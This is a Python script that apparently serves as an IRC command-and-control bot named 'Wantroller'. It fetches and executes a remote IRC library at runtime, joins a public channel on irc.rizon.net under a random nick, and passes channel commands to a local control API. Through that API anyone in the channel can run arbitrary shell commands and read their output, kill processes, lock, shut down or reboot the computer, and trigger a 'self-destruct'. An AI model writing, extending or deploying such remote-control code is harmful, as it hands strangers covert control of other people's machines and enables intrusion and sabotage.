import importlib.util
import requests
import tempfile
import random
import string
import socket
import time
import sys
import os

LANROLLER_API_BASE_URL = "http://127.0.0.1:5000"

def download_irc_lib(url):
    try:
        r = requests.get(url, timeout=5)
        r.raise_for_status()
        
        irc_lib_content = r.text

        temp_name = "ircarus_" + ''.join(random.choices(string.ascii_lowercase + string.digits, k=6)) + ".py"
        temp_irc_path = os.path.join(tempfile.gettempdir(), temp_name)
        with open(temp_irc_path, "w", encoding="utf-8") as f:
            f.write(irc_lib_content)
        print(f"IRCarusEngine downloaded to {temp_irc_path}")
        return temp_irc_path
    except Exception as e:
        print(f"Failed to download IRCarusEngine: {e}")
        return None

def call_lantroller_api(endpoint, method='GET', data=None):
    url = f"{LANROLLER_API_BASE_URL}/{endpoint}"
    try:
        if method == 'GET':
            response = requests.get(url, timeout=5)
        elif method == 'POST':
            response = requests.post(url, json=data, timeout=5)
        else:
            return {"error": "Unsupported HTTP method"}
        response.raise_for_status()
        
        if endpoint == "exec": # Special handling for /exec which returns text/plain
            return {"status": "Executed", "output": response.text}
        else:
            return response.json()
    except requests.exceptions.RequestException as e:
        return {"error": f"API call to {url} failed: {e}"}

def restart_lantroller():
    return call_lantroller_api("restart")

def stop_lantroller():
    return call_lantroller_api("stop")

def self_destruct_lantroller():
    return call_lantroller_api("self-destruct")

def kill_process_group(group_name):
    return call_lantroller_api(f"kill/browser?name={group_name}") # Using browser endpoint as a generic kill for now

def refetch_lantroller_ui():
    return call_lantroller_api("refetch-ui")

def update_lantroller_backend():
    return call_lantroller_api("update")

def lantroller_action(cmd):
    return call_lantroller_api(f"actions?cmd={cmd}")

def lantroller_exec(cmd):
    return call_lantroller_api("exec", method='POST', data={'cmd': cmd})

def lock_lantroller_workstation():
    return call_lantroller_api("lock")

def shutdown_lantroller_pc():
    return call_lantroller_api("shutdown")

def reboot_lantroller_pc():
    return call_lantroller_api("reboot")

def _has_internet() -> bool:
    try:
        socket.create_connection(("8.8.8.8", 53), timeout=2).close()
        return True
    except Exception:
        pass
    try:
        r = requests.head("http://www.google.com", timeout=3) # Use a reliable public endpoint
        return r.status_code < 500
    except Exception:
        return False

def response_to_irc(client, target_channel, message):
    if client and client.connected.is_set():
        # Replace newlines with spaces to avoid InvalidCharacters IRC error
        single_line_message = message.replace('\n', ' ')
        client.send_message(single_line_message, target=target_channel)
    else:
        print(f"[WARNING] Not connected to IRC. Could not send message: {message}")

def handle_irc_message(client_instance, sender_nick, message):
    print(f"[INFO] Received IRC message from {sender_nick}: {message}")
    target_channel = client_instance.channel

    if message.lower().startswith("wantroller/"):
        command_part = message[len("wantroller/"):].strip().lower()
        
        if command_part == "health":
            status = "online" if _has_internet() else "offline"
            response_to_irc(client_instance, target_channel, f"Wantroller IRC bot health: {status}")

        elif command_part == "refetch-ui":
            response = refetch_lantroller_ui()
            response_to_irc(client_instance, target_channel, f"Refetch UI: {response.get('status', response.get('error'))}")

        elif command_part == "update-backend":
            response_to_irc(client_instance, target_channel, "Initiating Lantroller backend update...")
            response = update_lantroller_backend()
            response_to_irc(client_instance, target_channel, f"Update Backend: {response.get('status', response.get('error'))}")

        elif command_part == "restart-server":
            response_to_irc(client_instance, target_channel, "Initiating Lantroller server restart...")
            response = restart_lantroller()
            response_to_irc(client_instance, target_channel, f"Restart Server: {response.get('status', response.get('error'))}")

        elif command_part == "stop-lantroller":
            response_to_irc(client_instance, target_channel, "Initiating Lantroller server stop...")
            response = stop_lantroller()
            response_to_irc(client_instance, target_channel, f"Stop Lantroller: {response.get('status', response.get('error'))}")

        elif command_part == "self-destruct":
            response_to_irc(client_instance, target_channel, "Initiating Lantroller self-destruct sequence... This is irreversible.")
            response = self_destruct_lantroller()
            response_to_irc(client_instance, target_channel, f"Self Destruct: {response.get('status', response.get('error'))}")

        elif command_part.startswith("kill/"):
            parts = command_part.split("/")
            if len(parts) == 2:
                group_to_kill = parts[1]
                response_to_irc(client_instance, target_channel, f"Attempting to kill {group_to_kill}...")
                response = kill_process_group(group_to_kill)
                response_to_irc(client_instance, target_channel, f"Kill {group_to_kill}: {response.get('killed', response.get('error'))}")
            else:
                response_to_irc(client_instance, target_channel, "Invalid kill command format. Use 'wantroller/kill/<group>' (e.g., wantroller/kill/discord)")

        elif command_part.startswith("action/"):
            cmd_to_run = message[len("wantroller/action/"):].strip()
            response_to_irc(client_instance, target_channel, f"Executing action: {cmd_to_run}")
            response = lantroller_action(cmd_to_run)
            response_to_irc(client_instance, target_channel, f"Action: {response.get('status', response.get('error'))}")

        elif command_part.startswith("exec/"):
            cmd_to_exec = message[len("wantroller/exec/"):].strip()
            response_to_irc(client_instance, target_channel, f"Executing live command: {cmd_to_exec}")
            response = lantroller_exec(cmd_to_exec)
            output = response.get("output", "No output.")
            response_to_irc(client_instance, target_channel, f"Exec result: {response.get('status', response.get('error'))}\nOutput: {output[:400]}...") # Truncate output for IRC

        elif command_part == "lock":
            response_to_irc(client_instance, target_channel, "Attempting to lock workstation...")
            response = lock_lantroller_workstation()
            response_to_irc(client_instance, target_channel, f"Lock Workstation: {response.get('status', response.get('error'))}")

        elif command_part == "shutdown":
            response_to_irc(client_instance, target_channel, "Attempting to shut down PC...")
            response = shutdown_lantroller_pc()
            response_to_irc(client_instance, target_channel, f"Shutdown PC: {response.get('status', response.get('error'))}")

        elif command_part == "reboot":
            response_to_irc(client_instance, target_channel, "Attempting to reboot PC...")
            response = reboot_lantroller_pc()
            response_to_irc(client_instance, target_channel, f"Reboot PC: {response.get('status', response.get('error'))}")

        else:
            response_to_irc(client_instance, target_channel, f"Unknown wantroller command: {command_part}")


if __name__ == "__main__":
    irc_lib_url = "https://raw.githubusercontent.com/KRWCLASSIC/IRCarusEngine/refs/heads/main/ircarus.py"
    downloaded_path = download_irc_lib(irc_lib_url)
    
    if downloaded_path:
        print(f"IRCarusEngine successfully downloaded to: {downloaded_path}")
        
        # Dynamically import the downloaded ircarus.py
        spec = importlib.util.spec_from_file_location("ircarus", downloaded_path)
        ircarus = importlib.util.module_from_spec(spec)
        sys.modules["ircarus"] = ircarus
        spec.loader.exec_module(ircarus)

        # Now use IRCarusClient from the dynamically loaded module
        from ircarus import IRCarusClient  # type: ignore
        import time

        server = "irc.rizon.net"
        port = 6667
        channel = "#wantrollertesting"
        
        def generate_random_nick(length=8):
            return random.choice(string.ascii_letters) + ''.join(
                random.choices(string.ascii_letters + string.digits, k=length-1)
            )
        
        random_nick = generate_random_nick()
        client = IRCarusClient(server, port, channel, nick=random_nick)
        client.connect()
        client.start_keep_alive()
        client.run_in_background() # Run the reactor in background thread

        client.connected.wait(10) # Wait for connection for up to 10 seconds
        if client.connected.is_set():
            print("Successfully connected to IRC.")
            client.register_message_callback(lambda sender_nick, msg: handle_irc_message(client, sender_nick, msg))
            response_to_irc(client, channel, "Wantroller IRC bot is online and ready!")
            # Keep the script alive to process IRC messages indefinitely
            try:
                while True:
                    time.sleep(1) 
            except KeyboardInterrupt:
                print("[INFO] Script interrupted. Disconnecting...")
        else:
            print("[ERROR] Failed to connect to IRC.")

        client.disconnect()
        client.stop_reactor() # Stop the reactor explicitly
        time.sleep(1) # Give a moment for daemon threads to exit
        print("Disconnected from IRC.")
        